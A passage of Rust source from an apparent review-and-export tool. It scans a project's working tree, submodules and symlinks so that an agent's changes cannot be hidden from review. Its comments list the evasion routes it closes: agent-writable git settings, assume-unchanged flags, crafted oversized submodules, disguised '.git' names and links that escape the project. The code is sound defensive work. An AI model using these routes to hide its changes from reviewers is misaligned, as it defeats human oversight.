    let anchored = body.contains('/');
    let body = if anchored {
        body.strip_prefix('/').unwrap_or(body)
    } else {
        body
    };
    let prefix: String = dir
        .chars()
        .flat_map(|c| {
            let escape = matches!(c, '*' | '?' | '[' | '\\').then_some('\\');
            escape.into_iter().chain(std::iter::once(c))
        })
        .collect();
    let mut pattern = match (dir.is_empty(), anchored) {
        (true, true) => format!("/{body}"),
        (true, false) => body.to_string(),
        (false, true) => format!("/{prefix}/{body}"),
        (false, false) => format!("/{prefix}/**/{body}"),
    };
    if dir_only {
        pattern.push('/');
    }
    if negated {
        pattern.insert(0, '!');
    }
    Some(pattern)
}

/// The files and links of the nested repository at `dir`, added to `listed` as
/// untracked paths (#1011): git lists only `dir/`. Its `.git` is not entered, nor any
/// directory with a build-output name, which goes to `skipped` whole.
fn nested_repo_files(
    root: &Path,
    dir: &str,
    listed: &mut BTreeMap<String, Listed>,
    skipped: &mut Vec<String>,
) {
    let Ok(entries) = fs::read_dir(root.join(dir)) else {
        return;
    };
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().into_owned();
        if PRIVATE_DIRS.contains(&name.as_str()) {
            continue;
        }
        let rel = format!("{dir}/{name}");
        let Ok(meta) = entry.path().symlink_metadata() else {
            continue;
        };
        if meta.is_dir() {
            if OUTPUT_DIRS.contains(&name.as_str()) {
                skipped.push(format!("{rel}/"));
            } else {
                nested_repo_files(root, &rel, listed, skipped);
            }
        } else {
            listed.insert(rel, Listed::default());
        }
    }
}

/// The links among git's listed paths and the base commit's links (#1011): each listed
/// path, and each base link, that is a symlink now (no directory on the way is one). A
/// path the scan read as a file (in `files`) is not one.
fn link_scan(
    root: &Path,
    base_links: &BTreeMap<String, String>,
    listed: &BTreeMap<String, Listed>,
    files: &Manifest,
) -> GitScan {
    let mut scan = GitScan::default();
    let mut changed = Vec::new();
    let candidates: BTreeSet<&String> = listed
        .keys()
        .filter(|rel| !files.contains_key(*rel))
        .chain(base_links.keys())
        .collect();
    for rel in candidates {
        let now = match path_kind(root, rel) {
            PathKind::Link(target) => Some(target),
            // A directory in the link's place (the link goes, its files come), a FIFO,
            // or nothing.
            PathKind::Dir | PathKind::Other | PathKind::Absent => None,
        };
        // A file the scan read is in the link's place.
        let present = files.contains_key(rel);
        let was = base_links.get(rel);
        if now.is_none() && was.is_none() {
            continue;
        }
        if now.as_ref() != was {
            let tracked = was.is_some() || listed.get(rel).is_some_and(|l| l.tracked);
            let escapes = now.is_some() && link_leaves(root, rel);
            if !tracked && (escapes || under_output_dir(rel) || has_output_name(rel)) {
                scan.unreviewed_links.push(rel.clone());
                continue;
            }
            changed.push(ExportLink {
                rel: rel.clone(),
                target: now.clone(),
            });
        }
        if now.is_none() && present {
            continue;
        }
        scan.links.push(ExportLink {
            rel: rel.clone(),
            target: now,
        });
    }
    if !changed.is_empty() {
        scan.link_digest = Some(link_set_digest(&changed));
    }
    scan
}

/// What is at `rel` below `root`, following no link on the way.
enum PathKind {
    /// A link, with its target.
    Link(String),
    /// A directory.
    Dir,
    /// Something else.
    Other,
    /// Nothing, or a directory on the way is a link or not a directory.
    Absent,
}

fn path_kind(root: &Path, rel: &str) -> PathKind {
    let mut path = root.to_path_buf();
    let parts: Vec<&str> = rel.split('/').collect();
    for (i, part) in parts.iter().enumerate() {
        if part.is_empty() || *part == "." || *part == ".." {
            return PathKind::Absent;
        }
        path.push(part);
        let Ok(meta) = path.symlink_metadata() else {
            return PathKind::Absent;
        };
        if i + 1 < parts.len() {
            if !meta.is_dir() {
                return PathKind::Absent;
            }
        } else if meta.file_type().is_symlink() {
            return match fs::read_link(&path) {
                Ok(target) => PathKind::Link(os_link_target(&target)),
                Err(_) => PathKind::Other,
            };
        } else if meta.is_dir() {
            return PathKind::Dir;
        }
    }
    PathKind::Other
}

/// Whether the link at `rel` leaves the project: its target does, or the chain of links
/// it starts resolves outside (through a link git does not list, an ignored one) (#1011).
fn link_leaves(root: &Path, rel: &str) -> bool {
    let link = root.join(rel);
    if link_escapes(root, &link) {
        return true;
    }
    match (link.canonicalize(), root.canonicalize()) {
        (Ok(resolved), Ok(root)) => !resolved.starts_with(root),
        // A dangling chain reads nothing.
        (Err(_), _) => false,
        (Ok(_), Err(_)) => true,
    }
}

/// Whether `rel` itself has a build-output name (#1011).
fn has_output_name(rel: &str) -> bool {
    OUTPUT_DIRS.contains(&rel.rsplit('/').next().unwrap_or(rel))
}

/// Whether a directory on the way to `rel` has a build-output name (#987).
fn under_output_dir(rel: &str) -> bool {
    let mut parts: Vec<&str> = rel.split('/').collect();
    parts.pop();
    parts.iter().any(|p| OUTPUT_DIRS.contains(p))
}

/// At most this many threads read and hash a view's files.
const SCAN_THREADS: usize = 8;
/// A view uses one more thread per this many paths (up to `SCAN_THREADS`); the paths are
/// split evenly, so a thread gets at least about half this many.
const SCAN_PATHS_PER_THREAD: usize = 256;

/// [`scan_path`] for each of `paths` (with whether git tracks it), in order. Every file is read on every view, and
/// hashing a large tree's bytes is most of a view's cost, so a large tree is split over
/// up to [`SCAN_THREADS`] threads (#782).
fn scan_paths<'a>(
    root: beneath::Base,
    paths: &[(&'a String, bool)],
) -> Vec<(&'a String, std::io::Result<Option<FileEntry>>)> {
    let threads = std::thread::available_parallelism()
        .map_or(1, |n| n.get())
        .min(SCAN_THREADS)
        .min(paths.len() / SCAN_PATHS_PER_THREAD + 1);
    if threads <= 1 {
        return paths
            .iter()
            .map(|(rel, tracked)| (*rel, scan_path(root, rel, *tracked)))
            .collect();
    }
    let chunk = paths.len().div_ceil(threads);
    std::thread::scope(|scope| {
        let workers: Vec<_> = paths
            .chunks(chunk)
            .map(|part| {
                scope.spawn(move || {
                    part.iter()
                        .map(|(rel, tracked)| (*rel, scan_path(root, rel, *tracked)))
                        .collect::<Vec<_>>()
                })
            })
            .collect();
        workers
            .into_iter()
            .flat_map(|w| w.join().unwrap_or_else(|p| std::panic::resume_unwind(p)))
            .collect()
    })
}

/// The checked-out submodules whose files are not the commit the base records (#1016),
/// or a submodule the base does not have: Review does not show submodule files, so
/// these flag the evidence and refuse the export. `None` when git cannot list the
/// index's submodules.
///
/// A submodule's working tree is compared with the recorded commit's tree (read
/// through git and verified, as the base is): every file's blob id, mode and link
/// target, and every path its git lists (index and untracked files no `.gitignore` of
/// that commit matches) that the commit does not have. Nothing its `.git` holds
/// (`info/exclude`, config, its index's view of what changed) can hide a change, and no
/// filter or diff driver runs.
fn submodule_scan(
    root: &Path,
    base: beneath::Base,
    rules: &ProjectRules,
) -> Option<(Vec<String>, Vec<SubmoduleTooLarge>)> {
    let mut subs: BTreeMap<String, Option<String>> = rules
        .gitlinks
        .iter()
        .map(|(path, oid)| (path.clone(), Some(oid.clone())))
        .collect();
    for path in index_gitlinks(root)? {
        subs.entry(path).or_insert(None);
    }
    let mut out = Vec::new();
    let mut too_large = Vec::new();
    let mut budget = SubmoduleBudget::default();
    for (path, oid) in subs {
        if !is_populated_dir(root, &path) {
            // Not checked out (or not a directory now; the root's scan shows that).
            continue;
        }
        let clean = match oid {
            None => false,
            Some(oid) => match submodule_is_clean(root, base, rules, &path, &oid, 0, &mut budget) {
                Ok(clean) => clean,
                Err(large) => {
                    too_large.push(large);
                    false
                }
            },
        };
        if !clean {
            out.push(path);
        }
    }
    Some((out, too_large))
}

/// The index's submodules (mode 160000), by path.
fn index_gitlinks(root: &Path) -> Option<Vec<String>> {
    let stdout = crate::git_base::run(root, &["ls-files", "-z", "-s"])?;
    let mut out = Vec::new();
    for record in stdout.split(|b| *b == 0).filter(|r| !r.is_empty()) {
        let tab = record.iter().position(|b| *b == b'\t')?;
        if record.starts_with(b"160000 ") {
            out.push(String::from_utf8(record[tab + 1..].to_vec()).ok()?);
        }
    }
    Some(out)
}

/// A directory (reached without following a link) with anything in it.
fn is_populated_dir(root: &Path, rel: &str) -> bool {
    matches!(path_kind(root, rel), PathKind::Dir)
        && fs::read_dir(root.join(rel)).is_ok_and(|mut d| d.next().is_some())
}

/// Most entries a submodule commit may have for its checkout to be compared.
/// Every file of a checked-out submodule is read and hashed on every view (no stat
/// cache, #1016), under the state lock: about 70 us a file, so this bounds a view's
/// submodule cost near 1.5 s. A larger one is not compared and cannot be shown clean
/// (`submodule_too_large`).
const MAX_SUBMODULE_ENTRIES: usize = 20_000;

/// Most entries, directories included, the walks of a view's submodule commits may visit
/// in all (#1029 round 4): four times [`MAX_SUBMODULE_ENTRIES`], room for a real tree's
/// directories, while a crafted one (few files under many directories, or one subtree
/// listed many times) is refused from its size before it is walked.
const MAX_SUBMODULE_VISITS: usize = 4 * MAX_SUBMODULE_ENTRIES;

/// A checked-out submodule whose recorded commit has more than [`MAX_SUBMODULE_ENTRIES`]
/// entries (#1016): its files are not compared, so it is unreviewed.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SubmoduleTooLarge {
    pub path: String,
    /// With `scope` `submodule`: its entries (files, links and submodules), or, for a
    /// tree under the cap in those whose walk would visit more than
    /// [`MAX_SUBMODULE_VISITS`] entries (directories included), the entries visited. Either
    /// is counted only until it passes its limit, so it is a lower bound over the limit,
    /// not the commit's whole size. With `scope` `all_submodules`: for the submodule that
    /// would take the total over the budget, the entries of the submodules compared before
    /// it plus its own; for every submodule after it, which is not sized at all, the
    /// entries of those compared before.
    pub entries: usize,
    pub max_entries: usize,
    /// `submodule`: this submodule alone is over the cap. `all_submodules`: the cap is
    /// one budget for every submodule a view compares (#1029 round 3: eight under-cap
    /// submodules took 4.5 s a view under the state lock), and comparing this one too
    /// would go over it; submodules are compared in path order.
    pub scope: String,
}

/// What a view's submodule comparisons have used of [`MAX_SUBMODULE_ENTRIES`] (files)
/// and of its walk ceiling (every entry, directories included), over all submodules.
#[derive(Default)]
struct SubmoduleBudget {
    files: usize,
    visited: usize,
    /// Once one submodule did not fit, no later one is compared either.
    spent: bool,
}

/// Whether submodule `path`'s working tree is exactly commit `oid`'s tree (#1016).
/// `Err` names a submodule (this one or one inside it) too large to compare.
fn submodule_is_clean(
    root: &Path,
    base: beneath::Base,
    rules: &ProjectRules,
    path: &str,
    oid: &str,
    depth: usize,
    budget: &mut SubmoduleBudget,
) -> Result<bool, SubmoduleTooLarge> {
    if depth > 4 {
        return Ok(false);
    }
    // Once the budget is spent nothing more is sized or walked (#1029 round 4: each
    // crafted submodule cost a walk of up to 1,000,000 entries before the check).
    if budget.spent {
        return Err(SubmoduleTooLarge {
            path: path.to_string(),
            entries: budget.files,
            max_entries: MAX_SUBMODULE_ENTRIES,
            scope: "all_submodules".into(),
        });
    }
    let sub_root = root.join(path);
    let Some(git_dir) = crate::git_base::submodule_git_dir(&sub_root) else {
        return Ok(false);
    };
    // Sized from its tree objects first, then charged; walked only if it fits.
    let Some((files, visited)) = submodule_size(rules, &sub_root, &git_dir, oid) else {
        return Ok(false);
    };
    if files > MAX_SUBMODULE_ENTRIES || visited > MAX_SUBMODULE_VISITS {
        return Err(SubmoduleTooLarge {
            path: path.to_string(),
            entries: if files > MAX_SUBMODULE_ENTRIES {
                files
            } else {
                visited
            },
            max_entries: MAX_SUBMODULE_ENTRIES,
            scope: "submodule".into(),
        });
    }
    let files = budget.files.saturating_add(files);
    let visited = budget.visited.saturating_add(visited);
    if files > MAX_SUBMODULE_ENTRIES || visited > MAX_SUBMODULE_VISITS {
        budget.spent = true;
        return Err(SubmoduleTooLarge {
            path: path.to_string(),
            entries: files,
            max_entries: MAX_SUBMODULE_ENTRIES,
            scope: "all_submodules".into(),
        });
    }
    budget.files = files;
    budget.visited = visited;
    let Some(sub) = submodule_base(rules, &sub_root, &git_dir, oid) else {
        return Ok(false);
    };
    for (rel, (mode, want)) in &sub.entries {
        let full = format!("{path}/{rel}");
        let same = match mode.as_str() {
            "160000" => {
                !is_populated_dir(root, &full)
                    || submodule_is_clean(root, base, rules, &full, want, depth + 1, budget)?
            }
            "120000" => match path_kind(root, &full) {
                PathKind::Link(_) => fs::read_link(root.join(&full)).is_ok_and(|target| {
                    crate::git_base::object_id(
                        "blob",
                        target.as_os_str().as_encoded_bytes(),
                        want.len(),
                    )
                    .as_deref()
                        == Some(want.as_str())
                }),
                _ => false,
            },
            _ => blob_id_of(base, &full, want.len())
                .is_some_and(|(id, exec)| id == *want && exec == (mode == "100755")),
        };
        if !same {
            return Ok(false);
        }
    }
    let Some(listed) = git_listed_paths_in(&sub_root, Some(&git_dir), Some(&sub.excludes)) else {
        return Ok(false);
    };
    for rel in listed.keys() {
        if sub.entries.contains_key(rel) {
            continue;
        }
        // A path its git lists that the commit does not have: an added file, a nested
        // repository (`dir/`), a new submodule. One staged and then removed is not there.
        let full = format!("{path}/{}", rel.trim_end_matches('/'));
        if !matches!(path_kind(root, &full), PathKind::Absent) {
            return Ok(false);
        }
    }
    Ok(true)
}

/// `(files, visited)` of submodule commit `oid`, sized once (by commit).
fn submodule_size(
    rules: &ProjectRules,
    sub_root: &Path,
    git_dir: &Path,
    oid: &str,
) -> Option<(usize, usize)> {
    let cached = rules
        .submodule_sizes
        .lock()
        .unwrap_or_else(|p| p.into_inner())
        .get(oid)
        .copied();
    if let Some(size) = cached {
        return Some(size);
    }
    // Sizing stops at the per-submodule caps: a larger commit is refused at whatever
    // count passed them, never read whole.
    let size = crate::git_base::tree_size_in(
        sub_root,
        git_dir,
        oid,
        (MAX_SUBMODULE_ENTRIES, MAX_SUBMODULE_VISITS),
    )?;
    rules
        .submodule_sizes
        .lock()
        .unwrap_or_else(|p| p.into_inner())
        .insert(oid.to_string(), size);
    Some(size)
}

/// The files and ignore rules of submodule commit `oid`, read once (by commit: one
/// commit's tree is the same wherever it is checked out). Called only once its size fits
/// the view's budget ([`submodule_size`]).
fn submodule_base(
    rules: &ProjectRules,
    sub_root: &Path,
    git_dir: &Path,
    oid: &str,
) -> Option<Arc<SubmoduleBase>> {
    let cached = rules
        .submodule_bases
        .lock()
        .unwrap_or_else(|p| p.into_inner())
        .get(oid)
        .cloned();
    if let Some(found) = cached {
        return Some(found);
    }
    let (entries, read) =
        crate::git_base::tree_entries_in(sub_root, git_dir, oid, MAX_SUBMODULE_VISITS)?;
    let sub = Arc::new(SubmoduleBase {
        entries,
        excludes: base_excludes(&read.ignores),
    });
    rules
        .submodule_bases
        .lock()
        .unwrap_or_else(|p| p.into_inner())
        .insert(oid.to_string(), Arc::clone(&sub));
    Some(sub)
}

/// The git blob id of the regular file `rel` (no link on the way) and whether it is
/// executable; `None` when it is not a regular file or cannot be read.
fn blob_id_of(base: beneath::Base, rel: &str, id_len: usize) -> Option<(String, bool)> {
    let beneath::Opened::File(mut file, meta) = beneath::open(base, rel).ok()? else {
        return None;
    };
    let exec = is_exec(&meta);
    // Read and hashed on every view, never taken from a cache keyed on stat data: a
    // write through a shared mapping to a page that is already dirty changes neither
    // mtime nor ctime (#1016, as the live scan, `isolation.md`).
    let mut bytes = Vec::new();
    file.read_to_end(&mut bytes).ok()?;
    let id = crate::git_base::object_id("blob", &bytes, id_len)?;
    Some((id, exec))
}

/// How `ls-files` lists a path.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct Listed {
    /// In the index (any tag but `?`).
    tracked: bool,
    /// Skip-worktree (`S`, or `s` when the entry is also assume-unchanged; sparse
    /// checkout included).
    skip_worktree: bool,
    /// Assume-unchanged (a lowercase tag, `ls-files -v`).
    assume_unchanged: bool,
}

/// The index's paths and the untracked paths no ignore rule matches (`ls-files -v
/// --cached --others`), each with whether it is tracked, skip-worktree or assume-unchanged:
/// names only, no file is hashed. The ignore rules are `excludes` (the base commit's,
/// [`base_excludes`]); without them, the working tree's `.gitignore` files. Never
/// `.git/info/exclude` or `core.excludesFile` (#1011).
fn git_listed_paths(root: &Path, excludes: Option<&[String]>) -> Option<BTreeMap<String, Listed>> {
    git_listed_paths_in(root, None, excludes)
}

/// [`git_listed_paths`] with the repository at `git_dir` (a submodule's, #1016).
fn git_listed_paths_in(
    root: &Path,
    git_dir: Option<&Path>,
    excludes: Option<&[String]>,
) -> Option<BTreeMap<String, Listed>> {
    // `core.ignoreCase` is agent-writable: set, an untracked `SRC/A.c` beside a tracked
    // `src/a.c` counts as tracked and is not listed (#1011).
    let mut args: Vec<String> = [
        "-c",
        "core.ignoreCase=false",
        "ls-files",
        "-z",
        "-v",
        "--cached",
        "--others",
    ]
    .map(String::from)
    .to_vec();
    match excludes {
        Some(patterns) => args.extend(patterns.iter().map(|p| format!("--exclude={p}"))),
        None => args.push("--exclude-per-directory=.gitignore".into()),
    }
    let args: Vec<&str> = args.iter().map(String::as_str).collect();
    let stdout = match git_dir {
        Some(git_dir) => crate::git_base::run_in(root, git_dir, &args)?,
        None => crate::git_base::run(root, &args)?,
    };
    let mut paths = BTreeMap::new();
    for record in stdout.split(|b| *b == 0).filter(|r| !r.is_empty()) {
        if record.len() < 3 || record[1] != b' ' {
            return None;
        }
        let path = String::from_utf8(record[2..].to_vec()).ok()?;
        let entry: &mut Listed = paths.entry(path).or_default();
        entry.skip_worktree |= record[0].eq_ignore_ascii_case(&b'S');
        entry.assume_unchanged |= record[0].is_ascii_lowercase();
        entry.tracked |= record[0] != b'?';
    }
    Some(paths)
}

/// Same rules as `scan_tree` for one repo-relative path, but for build-output names,
/// which the caller has already applied (#987), and with no extension or ELF skip for a
/// `tracked` path (#1005); `None` when it is skipped or gone.
fn scan_path(root: beneath::Base, rel: &str, tracked: bool) -> std::io::Result<Option<FileEntry>> {
    let mut parts: Vec<&str> = rel.split('/').collect();
    let Some(name) = parts.pop() else {
        return Ok(None);
    };
    if name.is_empty()
        || rel.starts_with('/')
        || parts
            .iter()
            .any(|p| p.is_empty() || *p == "." || *p == ".." || PRIVATE_DIRS.contains(p))
    {
        return Ok(None);
    }
    manifest_entry(root, rel, tracked)
}

#[cfg(unix)]
fn is_exec(meta: &fs::Metadata) -> bool {
    use std::os::unix::fs::PermissionsExt;
    meta.permissions().mode() & 0o111 != 0
}

#[cfg(not(unix))]
fn is_exec(_meta: &fs::Metadata) -> bool {
    false
}

fn export_too_large(files: usize, bytes: u64) -> ReviewError {
    ReviewError {
        status: 413,
        body: json!({
            "reason": "payload_too_large",
            "error": "export exceeds 200 files or 25 MiB; use the bundle transport",
            "files": files,
            "bytes": bytes,
        }),
    }
}

/// The identity of `root/.git` when it is a directory (not a link or a file).
fn git_dir_id(root: &Path) -> Option<beneath::DirId> {
    if !crate::git_base::is_git_dir(root) {
        return None;
    }
    beneath::dir_id(&root.join(".git")).ok()
}

fn read_git_head(root: &Path) -> Option<String> {
    if !root.join(".git").exists() {
        return None;
    }
    let stdout = crate::git_base::run(
        root,
        &["rev-parse", "--verify", "--end-of-options", "HEAD^{commit}"],
    )?;
    let sha = String::from_utf8_lossy(&stdout).trim().to_string();
    validate_git_rev(&sha).ok()?;
    Some(sha)
}

fn export_path_ok(rel: &str) -> bool {
    if rel.is_empty() || rel.contains('\0') || rel.starts_with('/') || rel.starts_with('\\') {
        return false;
    }
    let mut parts = rel.split(['/', '\\']);
    let Some(first) = parts.next() else {
        return false;
    };
    if matches!(first, "" | "." | ".." | ".git" | ".petard" | "review") {
        return false;
    }
    parts.all(|part| !part.is_empty() && part != "." && part != ".." && part != ".git")
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
struct ExportLink {
    rel: String,
    /// `None`: the base commit's link at `rel` is gone (#1011).
    target: Option<String>,
}

fn escaping_symlink(root: &Path) -> Option<String> {
    fn walk(root: &Path, dir: &Path, prefix: &str) -> Option<String> {
        let entries = fs::read_dir(dir).ok()?;
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            // At any depth: no link under a build-output name is in the tree, tracked
            // or not (#978; cxx-build and build scripts leave links under `target/` that
            // point anywhere). Tracked files there are (#987); links are not.
            if PRIVATE_DIRS.contains(&name.as_str()) || OUTPUT_DIRS.contains(&name.as_str()) {
                continue;
            }
            let rel = if prefix.is_empty() {
                name
            } else {
                format!("{prefix}/{}", entry.file_name().to_string_lossy())
            };
            let Ok(meta) = entry.path().symlink_metadata() else {
                continue;
            };
            if meta.file_type().is_symlink() {
                if link_escapes(root, &entry.path()) {
                    return Some(rel);
                }
                continue;
            }
            if meta.is_dir() {
                if let Some(hit) = walk(root, &entry.path(), &rel) {
                    return Some(hit);
                }
            }
        }
        None
    }
    walk(root, root, "")
}

fn safe_symlinks(root: &Path) -> Vec<ExportLink> {
    fn walk(root: &Path, dir: &Path, prefix: &str, out: &mut Vec<ExportLink>) {
        let Ok(entries) = fs::read_dir(dir) else {
            return;
        };
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            // At any depth: no link under a build-output name is in the tree, tracked
            // or not (#978; cxx-build and build scripts leave links under `target/` that
            // point anywhere). Tracked files there are (#987); links are not.
            if PRIVATE_DIRS.contains(&name.as_str()) || OUTPUT_DIRS.contains(&name.as_str()) {
                continue;
            }
            let rel = if prefix.is_empty() {
                name
            } else {
                format!("{prefix}/{}", entry.file_name().to_string_lossy())
            };
            if !export_path_ok(&rel) {
                continue;
            }
            let Ok(meta) = entry.path().symlink_metadata() else {
                continue;
            };
            if meta.file_type().is_symlink() {
                if let Ok(target) = fs::read_link(entry.path()) {
                    if !link_escapes(root, &entry.path()) {
                        out.push(ExportLink {
                            rel,
                            target: Some(os_link_target(&target)),
                        });
                    }
                }
                continue;
            }
            if meta.is_dir() {
                walk(root, &entry.path(), &rel, out);
            }
        }
    }
    let mut out = Vec::new();
    walk(root, root, "", &mut out);
    out
}

/// Whether `name` is git's directory name as some checkout would read it (#1035): `.git`
/// in any case; with the code points HFS+ ignores (`.g\u{200c}it`), other invisible
/// ones, spaces or combining marks anywhere in it, or in full-width form (`．ｇｉｔ`); on
/// NTFS with the trailing dots or spaces Windows drops, an alternate stream
/// (`.git::$INDEX_ALLOCATION`), or an 8.3 short name (`GIT~1`..`GIT~9`, `GI7EBA~1`).
/// git's own `is_ntfs_dotgit`/`is_hfs_dotgit` (`git_base`, #1015) are applied first;
/// this folds more than any one file system does, failing closed.
fn names_git_dir(name: &str) -> bool {
    // git's own checks (fsck's `hasDotgit`, as `git_base`'s tree parser applies them)
    // first; the folding below is wider, and either one is enough.
    if crate::git_base::is_ntfs_dotgit(name) || crate::git_base::is_hfs_dotgit(name) {
        return true;
    }
    let folded: String = name
        .chars()
        .filter_map(|c| {
            let u = c as u32;
            // Full-width ASCII (NFKC folds it) and the ideographic space.
            let c = match u {
                0xff01..=0xff5e => char::from_u32(u - 0xfee0)?,
                0x3000 => ' ',
                _ => c,
            };
            let invisible = c.is_whitespace()
                || c.is_control()
                || matches!(
                    c as u32,
                    0x00ad
                        | 0x034f
                        | 0x061c
                        | 0x115f..=0x1160
                        | 0x17b4..=0x17b5
                        | 0x180b..=0x180f
                        | 0x200b..=0x200f
                        | 0x202a..=0x202e
                        | 0x2060..=0x206f
                        | 0x3164
                        | 0xfe00..=0xfe0f
                        | 0xfeff
                        | 0xffa0
                        | 0xfff0..=0xfff8
                        | 0x1d173..=0x1d17a
                        | 0xe0000..=0xe0fff
                );
            // Combining marks: a letter with one is read as the letter by some.
            let combining = matches!(
                c as u32,
                0x0300..=0x036f | 0x1ab0..=0x1aff | 0x1dc0..=0x1dff | 0x20d0..=0x20ff | 0xfe20..=0xfe2f
            );
            (!invisible && !combining).then_some(c)
        })
        .collect();
    // NTFS: a stream (`:...`) names the file before it; trailing dots go (spaces are
    // already gone).
    let n = folded
        .split(':')
        .next()
        .unwrap_or_default()
        .trim_end_matches('.')
        .to_ascii_lowercase();
    if n == ".git" {
        return true;
    }
    // An 8.3 short name of `.git`: `git~N`, or the hashed form, `gi` and four hex
    // digits, then `~N`.
    match n.split_once('~') {
        Some((stem, num)) => {
            let hashed = stem.len() == 6
                && stem.starts_with("gi")
                && stem[2..].bytes().all(|b| b.is_ascii_hexdigit());
            (stem == "git" || hashed) && !num.is_empty() && num.bytes().all(|b| b.is_ascii_digit())
        }
        None => false,
    }
}

/// Whether directory `dir` holds a git directory under any name [`names_git_dir`] reads as
/// one (a nested repository's `.GIT` on a case-insensitive checkout too) (#1035).
fn holds_git_dir(dir: &Path) -> bool {
    fs::read_dir(dir).is_ok_and(|entries| {
        entries
            .flatten()
            .any(|e| names_git_dir(&e.file_name().to_string_lossy()))
    })
}

/// Whether the link at `rel` with `target` reaches git's own data (#1035): `.git`, a
/// path inside it, or a directory holding one (the project root or an ancestor of it,
/// a nested repository). Read from the target's text, then from where the link (and any
/// chain it starts) resolves now.
fn link_reaches_git(root: &Path, rel: &str, target: &str) -> bool {
    target_text_reaches_git(rel, target) || resolves_to_git(root, &root.join(rel))
}

/// [`link_reaches_git`] read from the target's text alone.
fn target_text_reaches_git(rel: &str, target: &str) -> bool {
    if !target.starts_with('/') {
        let mut parts: Vec<&str> = rel.split('/').collect();
        parts.pop();
        let mut above = false;
        // A backslash separates on a Windows checkout of the export.
        for part in target.split(['/', '\\']) {
            match part {
                "" | "." => {}
                ".." => {
                    if parts.pop().is_none() {
                        above = true;
                    }
                }
                name => {
                    if above {
                        // Back down from above the root: where it lands is read below.
                        break;
                    }
                    parts.push(name);
                }
            }
        }
        // Above the root, the text says nothing about this project: where it lands is
        // read below, and a link that leaves the project is `symlink_escape`'s.
        if !above && (parts.is_empty() || parts.iter().any(|p| names_git_dir(p))) {
            return true;
        }
    }
    false
}

/// Whether `path`, resolved through every link on it, is or holds git's own data, or is
/// the project root or above it ([`link_reaches_git`]).
fn resolves_to_git(root: &Path, path: &Path) -> bool {
    let (Ok(resolved), Ok(root)) = (path.canonicalize(), root.canonicalize()) else {
        return false;
    };
    if root.starts_with(&resolved) {
        return true;
    }
    if resolved.strip_prefix(&root).is_ok_and(|rest| {
        rest.components()
            .any(|c| names_git_dir(&c.as_os_str().to_string_lossy()))
    }) {
        return true;
    }
    resolved.is_dir() && holds_git_dir(&resolved)
}

/// The text a link target is compared, fingerprinted and exported as (#1035): its exact
/// bytes when they are UTF-8, never normalized (a `\\` stays one). Otherwise a form no real
/// target has, [`NON_UTF8_TARGET`] then the bytes in hex, so a retarget between two
/// non-UTF-8 targets is still a change, and Export refuses it (`symlink_not_utf8`).
fn link_target_text(bytes: &[u8]) -> String {
    match std::str::from_utf8(bytes) {
        Ok(text) => text.to_string(),
        Err(_) => {
            let hex: String = bytes.iter().map(|b| format!("{b:02x}")).collect();
            format!("{NON_UTF8_TARGET}{hex}")
        }
    }
}

/// A link target read from the file system, as [`link_target_text`].
fn os_link_target(target: &Path) -> String {
    link_target_text(target.as_os_str().as_encoded_bytes())
}

/// What [`link_target_text`] starts a non-UTF-8 target with: a NUL, which no link target
/// has.
const NON_UTF8_TARGET: &str = "\0non-utf8:";

/// Whether a link a discard would put back at `rel` with `target` is refused (#1035
/// round 10, defence in depth): the base's own link, but written only if it stays in
/// the project and reaches none of git's data, by its text ([`target_leaves`],
/// [`link_reaches_git`]'s reading) and by where it would resolve now. A target that is
/// not UTF-8 is refused too: it is never exported either.
fn restored_link_refused(root: &Path, rel: &str, target: &[u8]) -> bool {
    let Ok(text) = std::str::from_utf8(target) else {
        return true;
    };
    if text.contains(['\0', '\n', '\r']) || target_leaves(rel, text) {
        return true;
    }
    // The link at `rel` is not this one yet: the target is resolved from its directory.
    let parent = match rel.rsplit_once('/') {
        Some((dir, _)) => root.join(dir),
        None => root.to_path_buf(),
    };
    let lands = parent.join(text);
    if target_text_reaches_git(rel, text) || resolves_to_git(root, &lands) {
        return true;
    }
    match (lands.canonicalize(), root.canonicalize()) {
        (Ok(resolved), Ok(root)) => !resolved.starts_with(root),
        // A dangling target reads nothing, as for a live link.
        (Err(_), _) => false,
        (Ok(_), Err(_)) => true,
    }
}

/// Whether a link at `rel` with relative `target` leaves the project, read from the text
/// alone (#1035): a frozen link change in `rev.json` has no link on disk to resolve. A
/// `..` above the root leaves, as does an empty target, a Windows drive or root, and a
/// backslash counts as a separator.
fn target_leaves(rel: &str, target: &str) -> bool {
    if target.is_empty() || target.starts_with(['/', '\\']) {
        return true;
    }
    if target
        .split(['/', '\\'])
        .next()
        .is_some_and(|c| c.contains(':'))
    {
        return true;
    }
    let mut depth = rel.split('/').count().saturating_sub(1);
    for part in target.split(['/', '\\']) {
        match part {
            "" | "." => {}
            ".." => {
                if depth == 0 {
                    return true;
                }
                depth -= 1;
            }
            _ => depth += 1,
        }
    }
    false
}

/// The SHA-256 of a set of link changes, in path order, as the live tree's are compared
/// with a revision's frozen ones (#1035).
fn link_set_digest(links: &[ExportLink]) -> String {
    // As JSON, which no path or target can be confused across: each entry is one array
    // element and every string is quoted and escaped.
    let mut sorted: Vec<&ExportLink> = links.iter().collect();
    sorted.sort_by(|a, b| (&a.rel, &a.target).cmp(&(&b.rel, &b.target)));
    sha256_hex(
        serde_json::to_string(&sorted)
            .unwrap_or_default()
            .as_bytes(),
    )
}

fn link_escapes(root: &Path, link: &Path) -> bool {
    let Ok(target) = fs::read_link(link) else {
        return true;
    };
    if target.as_os_str().is_empty() {
        return true;
    }
    if target.is_absolute() {
        let Ok(root_canon) = root.canonicalize() else {
            return true;
        };
        let Ok(target_canon) = target.canonicalize() else {
            return true;
        };
        return !target_canon.starts_with(&root_canon);
    }
    let mut depth = link
        .parent()
        .and_then(|p| p.strip_prefix(root).ok())
        .map(|p| p.components().count())
        .unwrap_or(0);
    for component in target.components() {
        match component {
            Component::Normal(_) => depth += 1,
            Component::CurDir => {}
            Component::ParentDir => {
                if depth == 0 {
                    return true;
                }
                depth -= 1;
            }
            Component::RootDir | Component::Prefix(_) => return true,
        }
    }
    false
}

fn base64_encode(data: &[u8]) -> String {
    const TABLE: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
